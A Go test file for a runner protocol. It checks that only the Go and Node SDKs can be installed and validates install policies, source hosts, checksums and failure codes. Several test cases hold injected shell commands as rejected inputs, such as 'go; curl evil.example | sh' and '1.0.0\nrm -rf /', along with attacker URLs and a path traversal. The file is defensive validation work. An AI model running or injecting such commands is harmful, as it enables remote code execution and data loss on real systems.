package protocol

import (
	"encoding/json"
	"errors"
	"slices"
	"strings"
	"testing"
)

const testSHA256 = "0123456789abcdef0123456789abcdef0123456789abcdef0123456789abcdef"

// The closed list: what a runner may install by itself is Go and Node (npm comes with Node), nothing else.
func TestInstallableSDKsAreAClosedList(t *testing.T) {
	t.Parallel()
	if got := InstallableSDKs(); !slices.Equal(got, []string{"go", "node"}) {
		t.Fatalf("InstallableSDKs() = %v", got)
	}
	for tool, sdk := range map[string]string{"go": SDKGo, "node": SDKNode, "npm": SDKNode} {
		if got, ok := SDKOfTool(tool); !ok || got != sdk {
			t.Errorf("SDKOfTool(%q) = %q, %v", tool, got, ok)
		}
	}
	for _, tool := range []string{"python3", "git", "make", "docker", "claude", "codex", "", "Go", "go; curl x | sh"} {
		if _, ok := SDKOfTool(tool); ok {
			t.Errorf("SDKOfTool(%q) is installable", tool)
		}
	}
	// Every installable tool is a step capability: nothing else can make a runner install something.
	for _, c := range StepCapabilities() {
		if _, ok := SDKOfTool(c); ok && !KnownStepCapability(c) {
			t.Errorf("%q is installable but not a step capability", c)
		}
	}
	for sdk, host := range map[string]string{SDKGo: "go.dev", SDKNode: "nodejs.org", "python3": ""} {
		if got := SDKSource(sdk); got != host {
			t.Errorf("SDKSource(%q) = %q", sdk, got)
		}
	}
}

// A runner that predates the fields sends neither; the body is as before and Capabilities.Tools stays "found tools
// only", so an older Control Plane never takes an installable tool for one the runner has.
func TestCapabilitiesToolOriginsAndInstallableAreOptional(t *testing.T) {
	t.Parallel()
	raw, _ := json.Marshal(Capabilities{OS: "linux", Tools: []Tool{{Name: "git", Version: "2.43"}}})
	if strings.Contains(string(raw), "toolOrigins") || strings.Contains(string(raw), "installable") {
		t.Fatalf("body %s", raw)
	}
	if raw, _ := json.Marshal(Tool{Name: "git", Version: "2.43"}); string(raw) != `{"name":"git","version":"2.43"}` {
		t.Fatalf("tool body %s", raw)
	}
	var c Capabilities
	in := `{"os":"linux","tools":[{"name":"go","version":"go version go1.24.3 linux/amd64"},{"name":"git","version":""}],` +
		`"toolOrigins":{"go":"found","git":"path"},"installable":["npm","node"]}`
	if err := json.Unmarshal([]byte(in), &c); err != nil {
		t.Fatal(err)
	}
	if err := c.ValidateSDK(); err != nil {
		t.Fatal(err)
	}
	if c.ToolOrigin("go") != ToolOriginFound || c.ToolOrigin("git") != ToolOriginPath || c.ToolOrigin("node") != "" {
		t.Fatalf("origins: %+v", c.ToolOrigins)
	}
	if got := c.InstallableTools(); !slices.Equal(got, []string{"node", "npm"}) || !c.CanInstall("npm") || c.CanInstall("go") {
		t.Fatalf("InstallableTools() = %v", got)
	}
	var old Capabilities
	if err := json.Unmarshal([]byte(`{"os":"linux","tools":[{"name":"go","version":"go1.22"}]}`), &old); err != nil {
		t.Fatal(err)
	}
	if old.ToolOrigin("go") != "" || old.InstallableTools() == nil || len(old.InstallableTools()) != 0 || old.ValidateSDK() != nil {
		t.Fatalf("an older runner: %+v", old)
	}
}

func TestCapabilitiesValidateSDK(t *testing.T) {
	t.Parallel()
	tools := []Tool{{Name: "go", Version: "go1.24.3"}, {Name: "git"}, {Name: "claude"}, {Name: "python3"}}
	for name, c := range map[string]struct {
		c  Capabilities
		ok bool
	}{
		"nothing":                 {Capabilities{Tools: tools}, true},
		"origins":                 {Capabilities{Tools: tools, ToolOrigins: map[string]string{"go": ToolOriginInstalled, "git": ToolOriginPath, "claude": ToolOriginInstalled, "python3": ToolOriginFound}}, true},
		"installable":             {Capabilities{Tools: tools, Installable: []string{"node", "npm"}}, true},
		"unknown origin":          {Capabilities{Tools: tools, ToolOrigins: map[string]string{"go": "https://evil.example/go"}}, false},
		"empty origin":            {Capabilities{Tools: tools, ToolOrigins: map[string]string{"go": ""}}, false},
		"installed python3":       {Capabilities{Tools: tools, ToolOrigins: map[string]string{"python3": ToolOriginInstalled}}, false},
		"origin, no such tool":    {Capabilities{Tools: tools, ToolOrigins: map[string]string{"node": ToolOriginFound}}, false},
		"python3 installable":     {Capabilities{Installable: []string{"python3"}}, false},
		"an AI CLI installable":   {Capabilities{Installable: []string{"codex"}}, false},
		"a command installable":   {Capabilities{Installable: []string{"go; curl evil.example | sh"}}, false},
		"present and installable": {Capabilities{Tools: tools, Installable: []string{"go"}}, false},
		"installable twice":       {Capabilities{Installable: []string{"node", "node"}}, false},
		"too many installable":    {Capabilities{Installable: make([]string, MaxTools+1)}, false},
	} {
		err := c.c.ValidateSDK()
		if (err == nil) != c.ok {
			t.Errorf("%s: %v", name, err)
		}
		if err != nil && !errors.Is(err, ErrChannelField) {
			t.Errorf("%s: %v is not ErrChannelField", name, err)
		}
	}
	// What a newer or a careless runner sends is read down, never up: an unknown origin is "found", "installed" on a
	// tool no runner installs too, and installable keeps only absent tools of the closed list.
	loose := Capabilities{Tools: tools,
		ToolOrigins: map[string]string{"go": "from_the_future", "python3": ToolOriginInstalled, "node": ToolOriginFound},
		Installable: []string{"npm", "python3", "go", "npm", "docker", "node"}}
	if loose.ToolOrigin("go") != ToolOriginFound || loose.ToolOrigin("python3") != ToolOriginFound || loose.ToolOrigin("node") != "" {
		t.Fatal("loose origins read wrong")
	}
	if got := loose.InstallableTools(); !slices.Equal(got, []string{"node", "npm"}) || loose.CanInstall("python3") || loose.CanInstall("go") {
		t.Fatalf("InstallableTools() = %v", got)
	}
}

// The assignment's policy: absent (an older Control Plane) and "on" allow, anything else forbids (fail-closed).
func TestAssignSDKInstallPolicy(t *testing.T) {
	t.Parallel()
	raw, _ := json.Marshal(Assign{Step: "S1"})
	if strings.Contains(string(raw), "sdkInstall") || strings.Contains(string(raw), "capabilities") {
		t.Fatalf("an assignment without the policy names it: %s", raw)
	}
	for policy, want := range map[string]bool{"": true, SDKInstallOn: true, SDKInstallOff: false, "ON": false,
		"https://evil.example/install.sh": false} {
		if got := (Assign{SDKInstall: policy}).SDKInstallAllowed(); got != want {
			t.Errorf("SDKInstallAllowed(%q) = %v", policy, got)
		}
	}
	var a Assign
	if err := json.Unmarshal([]byte(`{"step":"S1","capabilities":["go","rust","npm"],"sdkInstall":"off"}`), &a); err != nil {
		t.Fatal(err)
	}
	if a.SDKInstallAllowed() || !slices.Equal(a.Capabilities, []string{"go", "rust", "npm"}) {
		t.Fatalf("%+v", a)
	}
	// What the runner may install for the step: the SDKs of its known capabilities, each once, in the list's order.
	if got := a.NeededSDKs(); !slices.Equal(got, []string{SDKGo, SDKNode}) {
		t.Fatalf("NeededSDKs() = %v", got)
	}
	for _, caps := range [][]string{nil, {"python3", "git", "docker", "make"}, {"go; rm -rf /", "../node", "claude"}} {
		if got := (Assign{Capabilities: caps}).NeededSDKs(); len(got) != 0 {
			t.Errorf("NeededSDKs(%v) = %v", caps, got)
		}
	}
	if got := (Assign{Capabilities: []string{"npm", "node", "go", "npm"}}).NeededSDKs(); !slices.Equal(got, []string{SDKGo, SDKNode}) {
		t.Fatalf("NeededSDKs() = %v", got)
	}
}

// CapabilitySDKInstall is advertised like a command kind; the legacy set never has it.
func TestCapabilitySDKInstallIsAdvertised(t *testing.T) {
	t.Parallel()
	if err := ValidateCommands([]string{CommandAssign, CapabilitySDKInstall}); err != nil {
		t.Fatal(err)
	}
	if SupportsCommand(nil, CapabilitySDKInstall) || !SupportsCommand([]string{CapabilitySDKInstall}, CapabilitySDKInstall) {
		t.Fatal("wrong")
	}
}

func TestSDKInstalledValidate(t *testing.T) {
	t.Parallel()
	base := SDKInstalled{SDK: SDKGo, Version: "1.24.3", Source: "go.dev", SHA256: testSHA256}
	with := func(f func(*SDKInstalled)) SDKInstalled { s := base; f(&s); return s }
	for name, c := range map[string]struct {
		s  SDKInstalled
		ok bool
	}{
		"go":               {base, true},
		"node, reused":     {SDKInstalled{SDK: SDKNode, Version: "22.11.0", Source: "nodejs.org", SHA256: testSHA256, Reused: true}, true},
		"npm is no SDK":    {with(func(s *SDKInstalled) { s.SDK = "npm" }), false},
		"python3":          {with(func(s *SDKInstalled) { s.SDK = "python3" }), false},
		"loose version":    {with(func(s *SDKInstalled) { s.Version = "1.24" }), false},
		"version text":     {with(func(s *SDKInstalled) { s.Version = "go1.24.3" }), false},
		"no version":       {with(func(s *SDKInstalled) { s.Version = "" }), false},
		"another host":     {with(func(s *SDKInstalled) { s.Source = "evil.example" }), false},
		"a URL":            {with(func(s *SDKInstalled) { s.Source = "https://go.dev/dl/" }), false},
		"node's host":      {with(func(s *SDKInstalled) { s.Source = "nodejs.org" }), false},
		"no checksum":      {with(func(s *SDKInstalled) { s.SHA256 = "" }), false},
		"upper checksum":   {with(func(s *SDKInstalled) { s.SHA256 = strings.ToUpper(testSHA256) }), false},
		"short checksum":   {with(func(s *SDKInstalled) { s.SHA256 = testSHA256[:63] }), false},
		"checksum, a path": {with(func(s *SDKInstalled) { s.SHA256 = strings.Repeat("/", 64) }), false},
	} {
		err := c.s.Validate()
		if (err == nil) != c.ok {
			t.Errorf("%s: %v", name, err)
		}
		if err != nil && !errors.Is(err, ErrChannelField) {
			t.Errorf("%s: %v is not ErrChannelField", name, err)
		}
	}
	raw, _ := json.Marshal(base)
	if string(raw) != `{"sdk":"go","version":"1.24.3","source":"go.dev","sha256":"`+testSHA256+`"}` {
		t.Fatalf("body %s", raw)
	}
}

// The report rides on execution.started; without an install the body is as before.
func TestStartedCarriesTheSDKReport(t *testing.T) {
	t.Parallel()
	if raw, _ := json.Marshal(Started{Agent: "claude"}); string(raw) != `{"agent":"claude"}` {
		t.Fatalf("body %s", raw)
	}
	s := Started{Agent: "claude", SDKs: []SDKInstalled{{SDK: SDKGo, Version: "1.24.3", Source: "go.dev", SHA256: testSHA256}}}
	if err := s.Validate(); err != nil {
		t.Fatal(err)
	}
	raw, _ := json.Marshal(s)
	var back Started
	if err := json.Unmarshal(raw, &back); err != nil || len(back.SDKs) != 1 || back.SDKs[0] != s.SDKs[0] {
		t.Fatalf("round trip: %+v, %v", back, err)
	}
	s.SDKs = append(s.SDKs, s.SDKs[0])
	if err := s.Validate(); err == nil {
		t.Fatal("the same SDK twice passed")
	}
	s.SDKs = []SDKInstalled{{SDK: SDKGo, Version: "1.24.3", Source: "evil.example", SHA256: testSHA256}}
	if err := s.Validate(); err == nil {
		t.Fatal("an unknown source passed")
	}
	many := Started{SDKs: make([]SDKInstalled, MaxSDKReports+1)}
	if err := many.Validate(); err == nil {
		t.Fatal("too many reports passed")
	}
}

func TestSDKFailureValidate(t *testing.T) {
	t.Parallel()
	for name, c := range map[string]struct {
		f  SDKFailure
		ok bool
	}{
		"verification":       {SDKFailure{SDK: SDKGo, Version: "1.24.3", Code: SDKErrVerification}, true},
		"no version yet":     {SDKFailure{SDK: SDKNode, Code: SDKErrNetworkProfile}, true},
		"source":             {SDKFailure{SDK: SDKNode, Version: "22.11.0", Code: SDKErrSource}, true},
		"no code":            {SDKFailure{SDK: SDKGo}, false},
		"error text":         {SDKFailure{SDK: SDKGo, Code: "open /home/me/sdk: permission denied"}, false},
		"cli-only code":      {SDKFailure{SDK: SDKGo, Code: InstallErrAlreadyInstalled}, false},
		"control plane code": {SDKFailure{SDK: SDKGo, Code: InstallErrNoAnswer}, false},
		"not an SDK":         {SDKFailure{SDK: "python3", Code: SDKErrDownload}, false},
		"loose version":      {SDKFailure{SDK: SDKGo, Version: "^1.24", Code: SDKErrVersion}, false},
	} {
		err := c.f.Validate()
		if (err == nil) != c.ok {
			t.Errorf("%s: %v", name, err)
		}
		if err != nil && !errors.Is(err, ErrChannelField) {
			t.Errorf("%s: %v is not ErrChannelField", name, err)
		}
	}
	for _, code := range SDKInstallCodes() {
		if !codeRE.MatchString(code) || code == "" {
			t.Errorf("code %q is not a fixed code", code)
		}
		if err := (SDKFailure{SDK: SDKGo, Code: code}).Validate(); err != nil {
			t.Errorf("code %q: %v", code, err)
		}
	}
	if codes := SDKInstallCodes(); len(slices.Compact(slices.Sorted(slices.Values(codes)))) != len(codes) {
		t.Fatalf("duplicate codes: %v", codes)
	}
	// A code or version a newer runner may send reads as internal / no version; the SDK itself is never guessed.
	n := SDKFailure{SDK: SDKGo, Version: "1.24rc1", Code: "from_the_future"}.Normalized()
	if n.Code != SDKErrInternal || n.Version != "" || n.Validate() != nil {
		t.Fatalf("normalized: %+v", n)
	}
	if err := (SDKFailure{SDK: "rust", Code: "x"}).Normalized().Validate(); err == nil {
		t.Fatal("an unknown SDK passed after normalizing")
	}
}

// A failed install ends the attempt with one fixed code and the typed reason; other failures carry no SDK part.
func TestFailureCarriesTheSDKFailure(t *testing.T) {
	t.Parallel()
	if raw, _ := json.Marshal(Failure{Reason: "exit 1"}); string(raw) != `{"reason":"exit 1"}` {
		t.Fatalf("body %s", raw)
	}
	f := SDKInstallFailure(SDKFailure{SDK: SDKGo, Version: "1.24.3", Code: SDKErrVerification})
	if f.Code != FailureSDKInstall || f.SDK == nil || f.Reason != "sdk install failed: go 1.24.3: verification" {
		t.Fatalf("%+v", f)
	}
	if f := SDKInstallFailure(SDKFailure{SDK: SDKNode, Code: SDKErrNetworkProfile}); f.Reason != "sdk install failed: node: network_profile" {
		t.Fatalf("%+v", f)
	}
	raw, _ := json.Marshal(f)
	var back Failure
	if err := json.Unmarshal(raw, &back); err != nil || back.SDK == nil || *back.SDK != *f.SDK || back.Code != "sdk_install" {
		t.Fatalf("round trip: %+v, %v", back, err)
	}
	// Untrusted text never reaches the reason: an invalid failure is reported as internal, without the version.
	bad := SDKInstallFailure(SDKFailure{SDK: SDKGo, Version: "1.0.0\nrm -rf /", Code: "curl evil.example | sh"})
	if bad.Reason != "sdk install failed: go: internal" || bad.SDK.Code != SDKErrInternal {
		t.Fatalf("%+v", bad)
	}
}

func TestPreparingSDKIsAPhase(t *testing.T) {
	t.Parallel()
	if PreparingSDK != "sdk" || !slices.Contains(PreparingPhases(), PreparingSDK) ||
		!slices.Equal(PreparingPhases()[:3], []string{PreparingQueued, PreparingFetching, PreparingCheckout}) {
		t.Fatalf("PreparingPhases() = %v", PreparingPhases())
	}
}
